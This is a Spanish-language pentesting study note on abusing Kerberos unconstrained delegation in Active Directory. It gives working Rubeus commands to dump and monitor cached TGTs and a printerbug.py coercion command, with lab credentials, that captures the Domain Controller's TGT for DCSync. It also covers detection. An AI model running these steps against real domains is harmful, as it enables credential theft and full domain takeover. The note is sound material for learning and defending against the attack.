---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: La delegación sin restricciones cachea el TGT de quien se autentica al host; combinada con coerción, roba el TGT del DC y lleva a DCSync
Fecha de actualización: 2026-11-22
Nota previa: "[[32 - Primer de delegación de Kerberos]]"
Nota siguiente: "[[34 - Delegación restringida (constrained)]]"
Area: "[[AD Delegación de Kerberos.base|Delegación de Kerberos]]"
---
---

<mark style="background: #ADCCFFA6;">La delegación sin restricciones (*unconstrained*) es la variante más peligrosa</mark>: un host marcado con ella guarda en memoria el **TGT completo** de cualquier usuario que se autentique contra él, y ese TGT permite suplantarlo contra **cualquier** servicio del dominio. Si comprometes un host con unconstrained delegation, cada autenticación entrante es una credencial reutilizable que cae en tu regazo — y con un empujón (coerción), la que cae es la del `Domain Controller`.

# El mecanismo: por qué el TGT acaba en el host

Cuando una cuenta tiene el bit `TRUSTED_FOR_DELEGATION` (`userAccountControl`, `0x80000` = `524288`), el KDC hace algo especial al emitir tickets de servicio hacia ella: <mark style="background: #FFB8EBA6;">incluye en el `TGS` una copia **forwardable del TGT del usuario**</mark>. El servicio, al recibir la conexión, extrae ese TGT y lo **cachea en LSASS** para poder presentarlo más tarde en nombre del usuario. Esa es la función legítima; el problema es que el TGT es una credencial completa, válida hacia todo, y queda almacenada en un host que el atacante puede controlar.

```mermaid
sequenceDiagram
    participant U as Usuario (víctima)
    participant KDC
    participant H as Host unconstrained (controlado)
    U->>KDC: TGS-REQ para el servicio de H
    KDC->>U: TGS que INCLUYE el TGT forwardable de U
    U->>H: Se autentica (entrega su TGT dentro del ticket)
    Note over H: El TGT de U queda cacheado en LSASS
    H->>H: Atacante extrae el TGT y suplanta a U
```

Clásicamente este era un fallo "pasivo": comprometes el host y **esperas** a que alguien interesante se conecte. El salto de calidad es forzar esa conexión.

# Paso 1: comprometer un host unconstrained y cosechar TGTs

Con privilegios de administrador local sobre el host unconstrained, `Rubeus` vuelca o vigila los TGT cacheados:

```powershell
.\Rubeus.exe triage                 # lista los tickets en memoria
.\Rubeus.exe dump /nowrap           # extrae el .kirbi (base64) de los TGT presentes
.\Rubeus.exe monitor /interval:5 /nowrap   # vigila y captura TGTs nuevos según llegan
```

<mark style="background: #FFB86CA6;">Cada TGT capturado se inyecta con `/ptt` y te convierte en ese usuario</mark>. Si un `Domain Admin` se conecta al host (una sesión RDP, un `dir \\host\share`), su TGT es tuyo y con él pides lo que quieras.

# Paso 2: no esperes — coacciona al DC

El ataque moderno no espera a la suerte: <mark style="background: #FF5582A6;">**fuerza** a una máquina de alto valor (idealmente el propio DC) a autenticarse contra tu host unconstrained</mark>, para capturar su TGT. Se usa una coacción de autenticación —`PrinterBug` (`MS-RPRN`), `PetitPotam` (`MS-EFSRPC`), `DFSCoerce`— apuntando al host unconstrained como destino:

```mermaid
flowchart LR
    A[Atacante en host unconstrained] -->|Rubeus monitor| A
    A -->|Coerción: PrinterBug/PetitPotam contra el DC| DC
    DC -->|Se autentica al host unconstrained| A
    A -->|Captura el TGT del DC01$| TGT[TGT de DC01$]
    TGT -->|Pass-the-Ticket + DCSync| DA[Dominio comprometido]
```

```powershell
# En el host unconstrained: vigila la llegada del TGT de la cuenta de máquina del DC
.\Rubeus.exe monitor /interval:5 /filter:DC01$ /nowrap
```

```shell-session
# Desde el atacante: coacciona al DC a autenticarse contra el host unconstrained
$ python3 printerbug.py inlanefreight.local/forend:Klmcargo2@172.16.5.5 UNCONSTRAINED-HOST
```

El TGT capturado es el de `DC01$` (la cuenta de máquina del Domain Controller). <mark style="background: #8000E1A6;">Con el TGT de un DC puedes hacer DCSync</mark> (la cuenta de máquina del DC tiene derechos de replicación): lo inyectas y vuelcas `krbtgt` ([[31 - DCSync]]) → dominio entero.

> [!info]+ Por qué el TGT del DC lleva a DCSync
> La cuenta de equipo de un Domain Controller (`DC01$`) es miembro implícito de los que pueden replicar el directorio. Su TGT te deja actuar como el DC, y DCSync no es más que pedir una replicación ([[31 - DCSync]]). El puente coerción→unconstrained→DCSync es el gemelo del coerción→relay→ADCS de [[47 - Vulnerabilidades bleeding-edge]]: misma coacción, distinto destino.

# El caso especial: la cuenta del DC ya es unconstrained

Los Domain Controllers tienen unconstrained delegation **por diseño**. Eso no te ayuda salvo que controles el DC; pero cualquier **otro** servidor que un administrador marcó como unconstrained (un servidor web antiguo, un IIS mal configurado) es el trampolín. Por eso enumerarlos ([[32 - Primer de delegación de Kerberos]]) es lo primero: `Get-DomainComputer -Unconstrained` que no sea un DC es un hallazgo de alto valor.

> [!warning]+ Detección y OPSEC
> La coerción deja una **autenticación de máquina inesperada** (el DC autenticándose a un servidor normal es anómalo), y la cosecha de TGT implica acceso a LSASS en el host unconstrained (ver [[70 - OPSEC de credential access]]). `Microsoft Defender for Identity` detecta tanto la coerción como el uso posterior del TGT del DC. La configuración de delegación en sí es un hallazgo de postura que PingCastle marca en rojo. Opsec a fondo en [[36 - Detección y OPSEC de delegación]].
>
> Fuentes: [Microsoft — Kerberos delegation](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview), [Dirk-jan Mollema — "Unconstrained delegation"](https://dirkjanm.io/krbrelayx-unconstrained-delegation-abuse-toolkit/), [Rubeus](https://github.com/GhostPack/Rubeus). Coerción en [[47 - Vulnerabilidades bleeding-edge]].
